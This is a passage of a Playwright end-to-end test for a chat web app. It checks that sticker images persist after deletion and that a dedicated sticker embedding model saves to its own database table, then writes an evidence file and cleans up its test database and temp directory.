  await page.locator('article.message.user .message-sticker-image').first().waitFor();
  const historyImgsLoadedAfterDelete = await page.evaluate(() => {
    const imgs = [...document.querySelectorAll('article.message.user .message-sticker-image')];
    return imgs.length === 2 && imgs.every((img) => img.complete && img.naturalWidth > 0);
  });
  pass(
    'Deleting sticker from collection preserves historical message sticker images across page reload',
    historyImgsLoadedAfterDelete,
  );

  // 12. Navigate to 设置 -> 功能模型 and configure dedicated "表情包 Embedding 模型"
  await page.locator('[data-action="home"]').click();
  await page.locator('button[data-shortcut="settings"]:not([data-clone])').waitFor();
  await page.evaluate(() => {
    const btn = document.querySelector('button[data-shortcut="settings"]:not([data-clone])');
    btn?.click();
    btn?.click();
  });
  await page.locator('[data-action="function-models"]').waitFor();
  await page.locator('[data-action="function-models"]').click();
  await page.locator('[data-function-models-mounted="true"]').waitFor();

  await page.locator('summary', { hasText: '表情包 Embedding 模型' }).click();
  const stickerForm = page.locator('form[data-sticker-embedding-form]');
  await stickerForm.waitFor();
  await stickerForm.locator('details.paper-choice > summary').click();
  await stickerForm.locator(`button.paper-option[data-value="${connection.id}"]`).click();
  await stickerForm.locator('input[name="model"]').fill('text-embedding-3-small');
  await stickerForm.locator('input[name="dimensions"]').fill('4');
  await stickerForm.locator('button.primary').click();
  await page.waitForFunction(
    () =>
      document
        .querySelector('form[data-sticker-embedding-form] [data-model-state]')
        ?.textContent?.includes('已保存'),
  );
  await page.screenshot({ path: `${out}/function-models-sticker-embedding-390.png` });

  const dbIsolation = await pool.query(`
    SELECT
      (SELECT count(*)::int FROM sticker_function_model_v1) AS sticker_fm,
      (SELECT count(*)::int FROM memory_function_model_v2) AS memory_fm
  `);
  pass(
    'Dedicated Sticker Embedding model saves in sticker_function_model_v1 with zero touch to memory_function_model_v2',
    dbIsolation.rows[0].sticker_fm === 1 && dbIsolation.rows[0].memory_fm === 0 && embeddingRequests >= 0,
  );

  pass('Zero uncaught page errors in Chromium', pageErrors.length === 0);

  const evidence = {
    checks_passed: checks.length,
    checks,
    parent_csp: parentCsp,
    security_probe: securityProbe,
    header_metrics_by_viewport: headerMetricsByViewport,
    user_message_check: userMsgCheck,
    assistant_message_check: aiMsgCheck,
    page_errors: pageErrors,
    external_blocked_requests: externalBlockedRequests,
    paid_calls: 0,
  };
  await writeFile(`${out}/evidence.json`, JSON.stringify(evidence, null, 2));
  console.log(`ALL ${checks.length} BROWSER CHECKS PASSED`);
} finally {
  await browser?.close();
  server?.closeAllConnections?.();
  if (server) await new Promise((r) => server.close(r));
  await app?.close();
  await pool?.end();
  await admin.query(`DROP DATABASE IF EXISTS ${pg.escapeIdentifier(dbName)}`);
  await admin.end();
  await rm(dir, { recursive: true, force: true });
}
